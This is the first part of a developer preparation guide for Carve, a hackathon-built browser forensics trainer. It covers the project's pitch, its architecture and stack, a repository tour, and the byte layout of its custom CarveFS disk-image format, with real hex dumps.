# Carve: preparation guide (DOCS.md)

This is the complete briefing for presenting, demoing, explaining and defending **Carve**, the browser-based digital forensics trainer built for hackathon brief **CS-01**. It assumes you have never seen the code. Every number, offset, constant, command, flag, key format and limit in here was read from the source (and, where it matters, checked by running the real code against the real case images). Section 11 contains full solutions and is marked as spoilers.

Sources read: `CLAUDE.md`, `README.md`, `PROBLEM_STATEMENT.txt`, `package.json`, `wrangler.jsonc`, `.github/workflows/ci.yml`, `scripts/gen-images.ts`, every file in `src/` (`fs`, `cases`, `term`, `ui`, `score.ts`, `evidence.ts`, `board.ts`, `api.ts`, `App.tsx`, `main.tsx`, `index.css`), `functions/`, `vite.config.ts`, `public/_headers`, the tsconfigs and `.oxlintrc.json`. Secrets files (`.env`, `.dev.vars`) were not opened.

**Contents**

1. The pitch
2. The problem (CS-01) and how Carve meets it
3. Quick facts
4. Architecture
5. Tech stack and why
6. Repository tour
7. CarveFS deep dive
8. File formats
9. Carving
10. The terminal
11. The cases (SPOILERS)
12. Scoring
13. Backend
14. Security and integrity model
15. UI walkthrough
16. Testing and CI
17. Deployment and operations
18. A 5-minute live demo script
19. Likely questions, with answers
20. Known limitations and future work
21. Glossary
22. Change log

---

## 1. The pitch

### One line

Carve is a forensics training range in the browser where every case is a real, byte-level disk image: trainees recover deleted, wiped and hidden files with Sleuth Kit-style commands, rebuild the timeline, and are graded on the server against a hash-based answer key they never get to see.

### 30-second version

Trainee investigators can't practise on real case data, and most "forensics games" are quizzes over a JSON file that pretends to be a disk. Carve is different: each incident is a script of filesystem operations (write, delete, wipe an inode, timestomp, reuse freed blocks) replayed byte by byte into a 256 KiB disk image. When a file is deleted, its directory entry goes but the inode and data stay, so `icat` genuinely recovers it. When later writes land on freed blocks, recovery is genuinely partial. When an inode is wiped, only signature carving finds the data. You investigate in a real terminal, tag what matters, order it on a timeline, pick which timestamp to trust, and the server re-scores everything. Three cases, easy to hard, plus an AI mentor that can see your session.

### 2-minute version

**The problem.** CS-01 asks for a practice tool with a fake corrupted filesystem where trainees recover deleted files, rebuild a timeline, and get scored on how much they recovered correctly. The hard part is making the "fake" filesystem behave like a real one, otherwise trainees learn to play a game instead of learning forensics.

**What Carve does.** Carve ships three fictional incidents: an employee who leaks client data before resigning (easy), a ransomware attack on a finance server (medium), and an accounts-payable fraud with forged timestamps (hard). Each case is a list of operations in TypeScript. A builder (`buildImage`) replays those operations into a real image format I designed, CarveFS: a superblock, a block bitmap, a 64-slot inode table and directory blocks, all little-endian. The browser downloads that exact image as a binary file and parses it with the same reader code the server uses. Nothing the trainee sees comes from a lookup table: `fls` walks directory blocks and the inode table, `istat` decodes an inode, `icat` follows block pointers, `carve` scans unallocated blocks for JPEG, PDF and ZIP signatures. The files themselves are real formats built from scratch: stored ZIPs with CRC32 and DOS timestamps, JPEGs with EXIF and GPS in TIFF IFDs, DOCX with `core.xml`, and PDFs with a valid cross-reference table. You can download the image and open it in a hex editor.

**The forensics traps are genuine.** Timestomping rewrites the $STANDARD_INFORMATION times but not the $FILE_NAME shadow, exactly how analysts catch it on NTFS. A photo's DateTimeOriginal is local time while its GPS time is UTC. ZIP entry times have no timezone and 2-second resolution. A deleted file's change time is the moment it was unlinked. A zip is hidden after a JPEG's end-of-image marker.

**Scoring and integrity.** You tag files (identified by SHA-256), drag them into order, and choose each item's true UTC time from the fields the tool extracts. Scoring is 40 recovery, 25 timeline order (pairwise concordance), 25 timestamp accuracy (within 60 seconds and read from the right field), 10 precision, minus 3 per decoy, 5 per hint and 2 per mentor question. The answer key, the case scripts and the hint text never reach the browser. The key is computed on the server by running the same reader and carver the trainee uses, so it cannot drift from the image, and every submission is re-graded server-side, with hint and mentor usage counted in Cloudflare KV rather than taken from the client.

**Stack.** React 19, Vite, Tailwind v4, xterm.js and dnd-kit on Cloudflare Pages, with three Pages Functions (leaderboard, hints, AI mentor on OpenRouter with a daily USD budget and a free Workers AI fallback). 143 tests, CI that fails if a committed image differs from its case script by one byte.

---

## 2. The problem (CS-01) and how Carve meets it

The brief, from `PROBLEM_STATEMENT.txt`:

> Cybersecurity, Privacy & Digital Forensics
> CS-01: Deleted-File & Metadata Recovery Trainer for Digital Forensics
> Trainee forensic investigators need practice recovering deleted/hidden files, but can't use real crime case data. Build a practice tool with a fake "corrupted" file system where trainees try to recover deleted files and rebuild a timeline of what happened, and the tool scores how much they recovered correctly.

(The original has a dash before "and the tool scores"; it is rendered as a comma here to keep this document dash-free. The wording is otherwise verbatim.)

### Requirement map

| Requirement in CS-01 | How Carve meets it | Where in the code |
|---|---|---|
| "Deleted-File & Metadata Recovery **Trainer**" for **trainee** investigators | Three cases of rising difficulty (Easy, Medium, Hard), a "Basic commands (free)" panel in every brief, written hints, an AI mentor that reads the trainee's session, and a debrief that explains where each correct timestamp comes from and why each item matters | `src/cases/meta.ts`, `src/ui/Workspace.tsx` (`Brief`, `Mentor`), `src/ui/Results.tsx`, `functions/api/mentor.ts` |
| Practice **recovering deleted** files | Deletes remove the directory entry and free bitmap bits but keep the inode and data. `fls -r -d /` lists deleted entries from the inode table, `icat <inode>` follows the surviving block pointers | `src/fs/image.ts` (`delete`), `src/fs/reader.ts` (`read`), `src/term/commands.ts` (`fls`, `icat`) |
| Practice recovering **hidden** files | Three kinds of hidden: dot-files and the inode `hidden` flag (`ls -a`), files whose inode was zeroed so they live only in unallocated space (`carve`), and a ZIP appended after a JPEG's FFD9 end marker (`carve <file>`) | `F_HIDDEN` in `reader.ts`, `wipe` op, `carveUnallocated` and `carveEmbedded` in `src/fs/carve.ts` |
| **Metadata** recovery | `istat` shows $SI MACB times and the $FN shadow, flags timestomping and overwritten blocks; `exif` decodes JPEG EXIF (including GPS) and DOCX `core.xml`; `unzip -l` shows DOS entry times; shell-history `#epoch` lines are offered as timestamps | `src/fs/formats.ts`, `src/evidence.ts`, `istat`/`exif`/`unzip` in `commands.ts` |
| **Can't use real crime case data** | All three incidents are fictional, written as operation scripts; domains are `.example`; the home footer says "All cases are fictional. No real case data is used." | `src/cases/*.ts`, `src/ui/Home.tsx` |
| A **fake "corrupted" file system** | CarveFS: a real on-disk layout (superblock, bitmap, inode table, directory blocks). "Corruption" is produced by the same mechanics as real disks: deleted entries, wiped inodes, freed blocks reallocated to new files (partial overwrite, flagged `(realloc)`), slack space, timestomped metadata | `src/fs/image.ts`, `src/fs/reader.ts` |
| Trainees **try to recover** | A Sleuth Kit-flavoured terminal (xterm.js) with 22 commands, plus a file explorer whose clicks inject the equivalent command into the terminal | `src/term/commands.ts`, `src/ui/Terminal.tsx`, `Explorer` in `Workspace.tsx` |
| **Rebuild a timeline** of what happened | Tagged items become cards on an evidence board; the trainee drags them into chronological order and picks each one's true UTC time from extracted candidates (inode, EXIF, docx, zip, history epochs) or types one | `Board`/`Card` in `Workspace.tsx`, `candidates()` in `src/evidence.ts` |
| The tool **scores how much they recovered correctly** | `score()`: 40 recovery, 25 pairwise order, 25 timestamp accuracy (±60 s and the right field), 10 precision, minus decoys, hints and mentor questions. Graded on the server against SHA-256 keys; leaderboard of the top 20 per case | `src/score.ts`, `functions/api/leaderboard.ts` |

---

## 3. Quick facts

| | |
|---|---|
| Live site | https://carve-forensics.pages.dev (Cloudflare Pages project `carve-forensics`) |
| Old URL | https://carve-a3h.pages.dev now serves only a `_redirects` file that 301-redirects every path to the same path on the new host |
| Repository | https://github.com/abhimangs/carve |
| Brief | CS-01, Deleted-File & Metadata Recovery Trainer for Digital Forensics |
| Cases | 3: The Resignation (Easy), Locked Ledger (Medium), Backdated (Hard); 5 evidence items and 3 decoys each |
| Frontend | React 19, Vite 8, Tailwind CSS v4, xterm.js 6 (+ fit addon), dnd-kit, Phosphor icons, self-hosted Geist and JetBrains Mono |
| Backend | Cloudflare Pages Functions (`/api/leaderboard`, `/api/hint`, `/api/mentor`), Workers KV (`LEADERBOARD` binding), Workers AI (`AI` binding), OpenRouter (`z-ai/glm-5.3-flash`) |
| Language and tooling | TypeScript (~6.0) everywhere, Bun (install, test runner, scripts), oxlint, GitHub Actions CI |
| Codebase size | 5,118 lines of non-test code: 4,354 in the non-test files of `src/` (`Workspace.tsx` alone is 887), 510 in `functions/`, 254 in `scripts/` + `vite.config.ts`. Tests: 1,702 lines in 8 files, 163 tests, 659 `expect()` calls. `src/fs/fixtures.ts` is 5 lines but 16.7 KB of base64 JPEGs |
| Build output (current `dist/`) | one JS bundle of 696,919 B (196,984 B gzipped), 38,992 B CSS, three 262,144 B case images, fonts |
| Disk image | 512 blocks × 512 B = 262,144 B (256 KiB), magic `CARVEFS1` |
| Scoring | 40 recovery + 25 order + 25 time + 10 precision = 100; −3 per decoy, −5 per hint, −2 per mentor question; floor 0 |

### Run it locally

```sh
bun install
bun run dev                     # Vite dev server; the carveDevApi plugin shims /api/* with the real score()
bun test                        # 163 tests (= bun run test); bun test -t "fraud" runs one by name
bun run gen:images              # rebuild public/cases/*.img from src/cases/*.ts
bun run check:images            # fail if a committed image differs from its case script
bun run check                   # lint + both typechecks + tests + build (CI runs check:images first)
bun run build                   # tsc -b && vite build -> dist/
wrangler pages dev --port 8788  # only for the real AI mentor; needs OPENROUTER_API in .dev.vars
bun run deploy                  # wrangler pages deploy --branch main --commit-dirty=true
```

`bun run dev` is the whole app except the AI mentor, which answers with a stub (see section 13). The Workspace needs a window at least 1024 px wide (Tailwind `lg`).

---

## 4. Architecture

### The two data paths

The central idea: **both the server and the browser read the same bytes through the same parser.** Case scripts exist only at build time and on the server; the browser only ever sees the image.

```text
   SERVER, TESTS, BUILD SCRIPT                                   BROWSER
   ===========================                                   =======

   src/cases/<id>.ts  (Case)                                     src/cases/meta.ts  (CASE_META)
   ops[] evidence[] decoys[] hints[]                             id, title, difficulty, label,
            |                                                    brief[], objectives[], skill[]
            v                                                    (pure data, no imports)
   buildImage(label, ops)        src/fs/image.ts                          |
   replays every Op into a                                                |
   262,144-byte Uint8Array                                                |
            |                                                             |
            +-------> scripts/gen-images.ts ----> public/cases/<id>.img   |
            |         (gen | --check)             (committed binary)      |
            |                                           |                 |
            |                                  static asset, fetched      |
            |                                  lazily, revalidated (304)  |
            |                                           v                 v
            |                                    loadImage(id)   src/cases/public.ts
            v                                           |
   new Disk(bytes)               src/fs/reader.ts       v
            |                                    new Disk(bytes)   (same reader)
            v                                           |
   loadCase(c)                   src/cases/index.ts     v
   locate() per Locator:                         run(ctx, line)   src/term/commands.ts
     {path}     -> Disk.read(ino)                fls istat icat carve exif unzip ...
     {carve}    -> carveUnallocated(disk)               |
     {embedded} -> carveEmbedded(file)                  v   tag <file>
   sha256() each -> Key                          Tag {sha, candidates[], t, pick}
     evidence[{sha, truth, timeSource, ...}]     candidates()   src/evidence.ts
     decoys[{sha, label, why}]                          |
            |                                           | Submit findings
            v                                           v
   functions/api/leaderboard.ts  <-------- POST /api/leaderboard
     validate body, rate limit                   {caseId, timeMs, name?,
     read hints:<case>:<ip>:<day>                 submission: {tagged: [sha...],
     read usage:<case>:<ip>:<day>                   timeline: [{sha, t, source}],
     score(key, submission)   src/score.ts          hints, questions}}
            |
            +--------> Graded {total, parts, per, decoys, penalties} ------> Results view
```

Two more server paths reuse `loadCase`: `functions/api/mentor.ts` builds the AI system prompt from the key (and maps the trainee's tagged SHA-256s onto evidence ids), and `functions/api/hint.ts` serves `Case.hints`, which only exist in the server bundle.

### The integrity rule

> The terminal commands and the UI read **only** through `Disk` and the carver. Case data is never read directly at runtime.

This one rule is what makes deletion, overwrites and carving genuine:

- If a file was deleted, the only way to see it is the inode table (`fls`, `istat`); the directory no longer lists it.
- If a deleted file's blocks were reused, `icat` returns the new owner's bytes for those blocks, because it really reads them.
- If an inode was wiped, nothing in the metadata points at the data; only a signature scan of unallocated blocks finds it.
- The answer key is the SHA-256 of what the **same** reader or carver returns for each evidence item, so if a case edit moved or damaged a file, the key would change with it (and `loadCase` throws if a locator finds nothing).

Corollaries that matter in Q&A:

- The browser never imports `src/cases/index.ts` or the case files. `src/cases/public.ts` (`CASE_META`, `loadImage`) is the only browser-safe entry point and `meta.ts` must stay pure data.
- Matching is by content hash, not by path or method. Recovering the same bytes by `icat` or by `carve` gives the same SHA-256 and scores the same.
- The image must be rebuilt (`bun run gen:images`) whenever a case changes, because the browser is served the committed image, not the script. CI's `check:images` enforces it.

---

## 5. Tech stack, and why each piece was chosen

| Piece | Version (package.json) | Why it was chosen |
|---|---|---|
| TypeScript | `~6.0.2` | One language for the image builder, the reader, the terminal, the UI and the Pages Functions. The server imports the same `src/fs`, `src/cases` and `src/score.ts` modules the browser uses, so grading and the trainee's view cannot disagree. Strict mode, `noUnusedLocals`, `erasableSyntaxOnly` |
| Bun | 1.3.x | Fast installs (`bun.lock`), a built-in test runner (`bun:test`) that runs TypeScript directly, and a script runner for `gen-images.ts` with no build step |
| Vite | `^8.3.0` | Fast dev server and production bundler. Its `configureServer` hook hosts `carveDevApi`, which serves `/api/*` in dev using the real `score()`, so `bun run dev` is a complete app |
| React | `^19.2.8` | Component state for a dense three-pane workspace; `StrictMode`; error boundaries (`Crash`) |
| Tailwind CSS v4 | `^4.3.3` via `@tailwindcss/vite` | Utility classes and a single `@theme` token block in `src/index.css` (dark only, amber accent), no separate CSS architecture to maintain |
| xterm.js | `@xterm/xterm ^6.0.0`, `@xterm/addon-fit ^0.11.0` | A real terminal emulator: ANSI colours, cursor, selection, a screen-reader mode. The point is to teach command-line forensics, so the terminal had to feel real |
| dnd-kit | `core ^6.3.1`, `sortable ^10.0.0`, `utilities ^3.2.2` | Accessible drag-and-drop for the timeline: pointer and keyboard sensors and screen-reader announcements |
| Phosphor icons | `^2.1.10` | Consistent icon set, tree-shakeable |
| Fontsource Geist and JetBrains Mono | `^5.3.0` | Self-hosted fonts, so the CSP can keep `font-src 'self' data:` with no third-party CDN |
| Cloudflare Pages | | Static hosting and serverless functions on the same origin (so the CSP can say `connect-src 'self'`), global edge, generous free tier, one `wrangler` deploy |
| Pages Functions (Workers runtime) | `compatibility_date 2026-06-01` | Server-side grading, hints and the mentor without running a server. WebCrypto `crypto.subtle.digest` exists in both browsers and Workers, so `sha256()` is shared code. Constraint: no `TextDecoder('latin1')`, hence the `latin1` helper in `bytes.ts` |
| Workers KV | `LEADERBOARD` binding | Simple key-value storage with TTLs for the leaderboard, per-IP hint and mentor counters, the daily spend counter and rate-limit buckets. Eventually consistent, which the code acknowledges (see section 13) |
| OpenRouter | model `z-ai/glm-5.3-flash` | Model-agnostic API that reports `usage.cost` per call, which feeds the daily USD budget; about $0.0002 per question per `CLAUDE.md` |
| Workers AI | `@cf/meta/llama-3.3-70b-instruct-fp8-fast` | Free fallback when the budget is spent or OpenRouter fails, so the mentor degrades instead of disappearing |
| oxlint | `^1.81.0` | Very fast linter with React hooks rules (`.oxlintrc.json`) |
| No file-format libraries | | ZIP, EXIF/TIFF, DOCX and PDF writers and readers are hand-built in `src/fs/formats.ts`: deterministic bytes (so images are reproducible and `check:images` works), Workers-compatible, tiny, and exactly controllable for the traps (DOS local times, GPS UTC vs local DateTimeOriginal) |


---

## 6. Repository tour

### Top level

| File | What it is |
|---|---|
| `PROBLEM_STATEMENT.txt` | The CS-01 brief, 4 lines |
| `README.md` | Public overview: why it is not a mock, case table, scoring table, stack, develop commands |
| `CLAUDE.md` | Engineering notes for AI-assisted work: commands, architecture, invariants (images are load-bearing, client never imports the key), backend details, UI conventions (dark only, amber accent, no em-dashes in copy) |
| `package.json` | Scripts (`dev`, `build`, `lint`, `preview`, `test`, `gen:images`, `check:images`, `typecheck`, `typecheck:fn`, `check`, `deploy`) and dependencies |
| `wrangler.jsonc` | Pages config: name `carve-forensics`, `pages_build_output_dir: "dist"`, `compatibility_date: "2026-06-01"`, `ai: { binding: "AI", remote: true }`, KV `LEADERBOARD` (id `66667302e4b44fe1b612fa0224bc055d`), vars `MENTOR_MODEL=z-ai/glm-5.3-flash` and `MENTOR_DAILY_USD=1`, `observability.enabled` |
| `index.html` | Shell page, `lang="en"`, title "Carve · Forensic Recovery Trainer", meta description, mounts `/src/main.tsx` |
| `vite.config.ts` | Vite config with the React and Tailwind plugins plus `carveDevApi()`, the dev-only `/api/*` shim (section 13) |
| `tsconfig.json`, `tsconfig.app.json`, `tsconfig.node.json`, `functions/tsconfig.json` | Project references. The app config includes `src` but excludes `src/**/*.test.ts` (bun:test types are not installed). The functions config uses `@cloudflare/workers-types` and includes `src/cases`, `src/fs` and `src/score.ts`, so `typecheck:fn` proves those modules are Workers-compatible |
| `.oxlintrc.json` | Plugins `react`, `typescript`, `oxc`; `rules-of-hooks` is an error; `exhaustive-deps`, `purity`, `only-export-components` warn |
| `.gitignore` | Ignores `.env`, `.env.*`, `.dev.vars`, `.dev.vars.*`, `.wrangler`, `dist`. A comment insists `public/cases/*.img` must never be ignored |
| `.github/workflows/ci.yml` | CI (section 16) |
| `bun.lock` | Lockfile; CI installs with `--frozen-lockfile` |
| `public/_headers` | Security and cache headers for Pages (section 14) |
| `public/favicon.svg` | Dark square with amber "lines of text" and a red stroke |
| `public/cases/{insider,ransomware,fraud}.img` | The three prebuilt 262,144-byte CarveFS images. Committed, load-bearing |
| `scripts/gen-images.ts` | Builds or checks the images (section 16) |

### `src/fs/`: the filesystem and formats (server and browser)

| File | What it does | Key exports |
|---|---|---|
| `bytes.ts` | Byte primitives shared by everything | `te`/`td` (UTF-8 TextEncoder/Decoder), `latin1.decode` (one char per byte, Workers-safe), `u16`/`u32` (little-endian reads; `u32` is unsigned via `>>> 0`), `w16`/`w32` (writes that throw `RangeError` when out of bounds instead of silently corrupting), `concat`, `toBytes`, `b64`, `indexOf` (byte-sequence search), `crc32` (table-driven, polynomial `0xedb88320`), `sha256` (WebCrypto, lower-case hex), `unix(iso)` (rejects strings without a trailing `Z`, returning `NaN`), `fmtTime` (`'2024-03-14 09:12:00 UTC'`, `0` renders as `-`), `ep(iso)` (the `#<epoch>` line bash writes when `HISTTIMEFORMAT` is set) |
| `reader.ts` | CarveFS geometry and the parser. Everything the trainee sees is parsed here | Constants `BS`, `NBLOCKS`, `NINODES`, `INODE_SIZE`, `BITMAP_BLK`, `ITABLE_BLK`, `DATA_BLK`, `ROOT`, `MAX_PTRS`, `MAGIC`, flags `F_ALLOC`/`F_DEL`/`F_HIDDEN`; types `Inode`, `DirEntry`; class `Disk` with `label`, `inode()`, `inodes()`, `blockAllocated()`, `unallocated()`, `blockOwner()`, `block()`, `read()`, `overwritten()`, `readDir()`, `resolve()`, `path()` |
| `image.ts` | The builder: replays a case's ops into an image | type `Op` (`mkdir`, `write`, `access`, `delete`, `wipe`, `stomp`), `buildImage(label, ops)` returning `{ bytes, inoOf, startOf }` |
| `carve.ts` | Signature carving | type `Carved` (`offset`, `type` `'jpg' \| 'pdf' \| 'zip' \| 'docx'`, `bytes`), `carveUnallocated(disk)`, `carveEmbedded(bytes)` |
| `formats.ts` | Real file formats written from scratch, plus their parsers | `zip()`, `unzipList()`, `unzipRead()`, types `ZipIn`/`ZipEntry`; `jpegWithExif()`, `readExif()`, type `Exif`; `docx()`, `readDocx()`, type `DocMeta`; `pdf()`; `sniff()` (a `file(1)`-like type guesser) |
| `fixtures.ts` | Four tiny JPEGs as base64 (generated with ImageMagick `-strip`): `upload_confirmJpg` (240×140, 3,901 B), `wallpaperJpg` (240×140, 3,735 B), `photoJpg` (240×140, 1,774 B), `receiptJpg` (200×140, 2,935 B) | the four constants |

### `src/cases/`: incidents and answer keys

| File | What it does | Key exports |
|---|---|---|
| `meta.ts` | The client-safe manifest: everything the browser may see. Pure data, imports nothing | type `CaseMeta` (`id`, `title`, `difficulty`, `label`, `brief[]`, `objectives[]`, `skill[]`), `CASE_META` |
| `public.ts` | The only case module the browser imports | re-exports `CASE_META`; `loadImage(id)` fetches `/cases/<id>.img` and returns `{ meta, disk }` |
| `index.ts` | Server and tests only. Joins metadata with ops and answer keys and computes keys | types `Locator`, `Evidence`, `Case`, `KeyItem`, `Key`, `Loaded`; `CASES = [insider, ransomware, fraud]`; `loadCase(c)` |
| `insider.ts`, `ransomware.ts`, `fraud.ts` | The three cases: `...CASE_META[i]` plus `ops`, `evidence`, `decoys`, `hints` | `insider`, `ransomware`, `fraud` |

### `src/term/`

| File | What it does | Key exports |
|---|---|---|
| `commands.ts` | The Sleuth Kit-flavoured shell. Every command reads raw image bytes through `Disk` | `C` (ANSI colour helpers), types `Target` and `Ctx`, `RECOVERED = '/recovered'`, `absPath()`, `target()`, `strings()`, `HELP` (the command table), `run(ctx, line)`, `complete(ctx, line)` |

### `src/` root modules

| File | What it does | Key exports |
|---|---|---|
| `score.ts` | Pure scoring, shared by the browser, the leaderboard function and the dev shim | type `Submission`, `W` (all weights), `score(key, s)`, type `Score` |
| `evidence.ts` | The timestamp candidates offered on each evidence card | types `Candidate` and `Tag`, `candidates(disk, target)`, `describe(c)` |
| `board.ts` | The leaderboard wire contract, shared by browser, function and shim | types `Row`, `Graded`, `PostResult`; `LB_PER_MIN = 10`, `LB_MIN_MS = 5_000`, `LB_MAX_MS = 6 * 60 * 60 * 1000` |
| `api.ts` | Every network call the browser makes | `ApiError` (with `status`), `askMentor()` (35 s timeout), `fetchHint()` (10 s), `getBoard()` (8 s), `grade()` (15 s; clamps `timeMs` into [`LB_MIN_MS`, `LB_MAX_MS`]), type `MentorCtx` |
| `main.tsx` | Entry: imports fonts and CSS, renders `<StrictMode><Crash><App/></Crash></StrictMode>` | |
| `App.tsx` | View router (`home` / `case` / `results`), image loading, submission, best-score storage, `Toast` | default `App`, `Toast` |
| `index.css` | Tailwind import, xterm CSS, `@theme` tokens (`--color-bg: #0b0d10`, `--color-amber: #f0a73a`, `--color-ok: #4cc38a`, `--color-bad: #e5534b`, `--color-info: #6cb6ff` and more), focus ring, reduced-motion-aware `.rise` animation | |

### `src/ui/`

| File | What it does |
|---|---|
| `Home.tsx` | Landing page; `useRealPreview()` loads case 1's image and renders real `fls` output and a recovered screenshot |
| `Workspace.tsx` | The investigation screen: header, `Explorer`/`TreeRow`, `Terminal`, `Viewer` (with `Hex`, `KV`, `useBlobUrl`), and the right-hand tabs `Brief`, `Board`/`Card` (evidence timeline) and `Mentor`/`Turn`; session persistence |
| `Terminal.tsx` | xterm.js front end: input editing, history, tab completion, a single command queue, multi-line paste, copy and paste keys, GUI command injection, focus management |
| `Results.tsx` | Score report, true timeline, decoys, mentor debrief, leaderboard post |
| `bits.tsx` | `Difficulty` badge and `Md`, a tiny markdown renderer that emits text nodes only |
| `Crash.tsx` | Error boundary with Continue and Reload |

### `functions/`: Cloudflare Pages Functions

| File | Route | Exports |
|---|---|---|
| `env.ts` | (shared) | type `Env`, `json()` (adds `cache-control: no-store`), `log()` (one JSON line to stderr), `clientIp()`, `tooBig()`, `dayStamp()`, `limited()` (per minute), `limitedDaily()` |
| `api/leaderboard.ts` | `GET /api/leaderboard?case=<id>`, `POST /api/leaderboard` | `onRequestGet`, `onRequestPost` |
| `api/hint.ts` | `POST /api/hint` | `onRequestPost` |
| `api/mentor.ts` | `POST /api/mentor` | `onRequestPost`, plus `evidenceBlock`, `buildSystem`, `buildSession`, `buildMessages` (exported for reuse and testing) |

### Tests (`bun test`)

`src/fs/bytes.test.ts`, `src/cases/index.test.ts`, `src/selfcheck.test.ts`, `src/score.test.ts`, `src/evidence.test.ts`, `src/term/commands.test.ts` (section 16).

---

## 7. CarveFS deep dive

CarveFS is a deliberately small, ext-like filesystem. It borrows ext's shape (superblock, bitmap, inode table, directory blocks, direct block pointers) and NTFS's two sets of timestamps ($STANDARD_INFORMATION and $FILE_NAME), because the second is what makes timestomping detectable and is a core skill to teach.

### Geometry (`src/fs/reader.ts`)

| Constant | Value | Meaning |
|---|---|---|
| `BS` | 512 | Block size in bytes |
| `NBLOCKS` | 512 | Blocks per image, so 512 × 512 = 262,144 B (256 KiB) |
| `NINODES` | 64 | Inode slots. Slot 0 is never used; `inodes()` scans 1 to 63 |
| `INODE_SIZE` | 128 | Bytes per inode |
| `BITMAP_BLK` | 1 | Block holding the block bitmap |
| `ITABLE_BLK` | 2 | First block of the inode table |
| `DATA_BLK` | 18 | `ITABLE_BLK + (NINODES * INODE_SIZE) / BS` = 2 + 8192/512; first data block |
| `ROOT` | 1 | Inode number of `/` |
| `MAX_PTRS` | 22 | Direct block pointers per inode, so the largest file is 22 × 512 = 11,264 B |
| `MAGIC` | `'CARVEFS1'` | First 8 bytes of the image |

Layout on disk:

```text
 block 0        superblock (MAGIC, geometry, volume label)
 block 1        block bitmap (1 bit per block, bit set = allocated)
 blocks 2..17   inode table: 64 slots x 128 B = 8,192 B
 blocks 18..511 data area: directory blocks and file contents (494 blocks)
```

### Superblock (block 0)

Written by `buildImage`:

| Offset | Size | Field | Value |
|---|---|---|---|
| 0 | 8 | magic | ASCII `CARVEFS1` |
| 8 | u32 | block size | 512 |
| 12 | u32 | block count | 512 |
| 16 | u32 | inode count | 64 |
| 20 | u32 | bitmap block | 1 |
| 24 | u32 | inode table block | 2 |
| 28 | u32 | first data block | 18 |
| 32 | u32 | root inode | 1 |
| 40 | up to 31 B | volume label | e.g. `NWA-WS-0142` (`label.slice(0, 31)`), NUL padded |

The real first 48 bytes of `insider.img`:

```text
43 41 52 56 45 46 53 31  00 02 00 00  00 02 00 00  40 00 00 00  01 00 00 00
02 00 00 00  12 00 00 00  01 00 00 00  00 00 00 00  4e 57 41 2d 57 53 2d 30 31 34 32 ...
"CARVEFS1"   512          512          64           1
2            18           1            (unused)     "NWA-WS-0142"
```

The reader validates only the magic (`new Disk()` throws `'not a CarveFS image'` otherwise) and reads the label from bytes 40 to 71 (trailing NULs stripped). It uses its compiled-in constants for geometry rather than the superblock fields; the fields are there so the image is self-describing in a hex editor.

### Block bitmap (block 1)

One bit per block, little-endian bit order inside each byte: block `b` is bit `b & 7` of byte `BITMAP_BLK * BS + (b >> 3)`. `buildImage` marks blocks 0 to 17 allocated up front. `Disk.blockAllocated(b)` reads the bit; `Disk.unallocated()` lists free blocks from 18 to 511.

Real bytes from `insider.img` (offset 512): `ff ff ff ff 9e 03 20 00 ...`. So blocks 0 to 31 are allocated; byte 4 = `0x9e` = binary `10011110` means block 32 free (deleted `grocery.txt`), 33 to 36 allocated (`offsite_2024.jpg`), 37 and 38 free (deleted `Crestline_Offer.pdf`), 39 allocated; byte 5 = `0x03` (40, 41 allocated; 42 to 47 free); byte 6 = `0x20` (block 53, the new `.bash_history`).

### Inode layout (128 bytes, little-endian)

Documented at the top of `reader.ts` and mirrored by the `OFF` table in `image.ts`. Inode `n` lives at byte `ITABLE_BLK * BS + n * INODE_SIZE` = `1024 + 128n`.

| Offset | Size | Field (`OFF` key) | Notes |
|---|---|---|---|
| 0 | u8 | `mode` | 0 free, 1 file, 2 dir |
| 1 | u8 | `flags` | bit values 1 `F_ALLOC`, 2 `F_DEL`, 4 `F_HIDDEN` |
| 2 | u16 | `parent` | parent directory inode (survives deletion, like $FN's parent reference) |
| 4 | u32 | `size` | bytes |
| 8 | u32 | `m` | $SI modified (Unix seconds) |
| 12 | u32 | `a` | $SI accessed |
| 16 | u32 | `c` | $SI changed |
| 20 | u32 | `b` | $SI born (created) |
| 24 | u32 | `fnB` | $FN born, the shadow copy timestomping tools do not touch |
| 28 | u32 | `fnM` | $FN modified |
| 32 | u16 | `nb` | number of blocks in use |
| 34 | u8 | `nameLen` | at most 48 |
| 36 to 83 | 48 B | `name` | UTF-8 file name, stored in the inode (like $FN) so a deleted file keeps its name |
| 84 to 127 | 22 × u16 | `ptr` | direct block pointers |

Real inode 19 of `insider.img` (the deleted original `.bash_history`), at offset 3,456:

```text
01 02 03 00 98 01 00 00 55 65 d3 67 55 65 d3 67 55 65 d3 67 f7 63 d3 67
f7 63 d3 67 f7 63 d3 67 01 00 0d 00 2e 62 61 73 68 5f 68 69 73 74 6f 72 79 ...
mode=1 (file), flags=2 (F_DEL), parent=3, size=0x198=408
m=a=c=0x67d36555 (2025-03-13 23:08:05)  b=0x67d363f7 (23:02:15)
fnB=fnM=23:02:15  nb=1  nameLen=13 ".bash_history"  ...  ptr[0]=0x2a=42
```

`Disk.inode(n)` decodes all of this into an `Inode` object: `mode` (`'free' | 'file' | 'dir'`), `allocated`, `deleted`, `hidden`, `parent`, `size`, `mtime`, `atime`, `ctime`, `btime`, `fnBtime`, `fnMtime`, `blocks` (the first `min(nb, 22)` pointers) and `name`.

### Directory entry format

A directory's content (read through its own inode, like any file) is a packed list of entries, terminated by three zero bytes:

| Bytes | Field |
|---|---|
| 0 to 1 | u16 inode number |
| 2 | u8 name length |
| 3 to 3+len | name, UTF-8 |
| terminator | `00 00 00` |

Real root directory of `insider.img` (block 19): `02 00 04 "home" 08 00 03 "tmp" 00 00 00`. `Disk.readDir(ino)` stops at an entry whose inode and length are both 0, and skips entries whose inode is 0 (never written today). When a file is deleted, the builder rewrites the parent directory **without** that entry (it is removed, not zeroed), so a live walk can no longer reach it.

### The operations (`Op` in `src/fs/image.ts`)

Each op carries an ISO UTC time `t` (parsed by `unix()`, which rejects a missing `Z`). Times are explicit, so op order only affects allocation and inode numbering.

| Op | Fields | What the builder does |
|---|---|---|
| `mkdir` | `path`, `t` | Allocates a new inode (mode 2), writes an empty directory (one block containing the 3-byte terminator), appends the entry to the parent directory (the parent's M and C become `t`) |
| `write` | `path`, `t`, `data`, `hidden?`, `reuse?`, `as?` | If the path does not resolve, creates an inode (mode 1, `F_ALLOC` plus `F_HIDDEN` if `hidden`; all four $SI times and both $FN times set to `t`; name truncated to 48 bytes) and adds a directory entry. Then writes the content (see "content writes" below) and sets M, A and C to `t`. A rewrite of an existing path keeps the inode, its B time and its $FN times. `reuse: true` allocates first-fit (onto freed blocks). `as` names this exact inode in the answer-key maps (`inoOf`, `startOf`), for an old file that is later deleted and recreated at the same path |
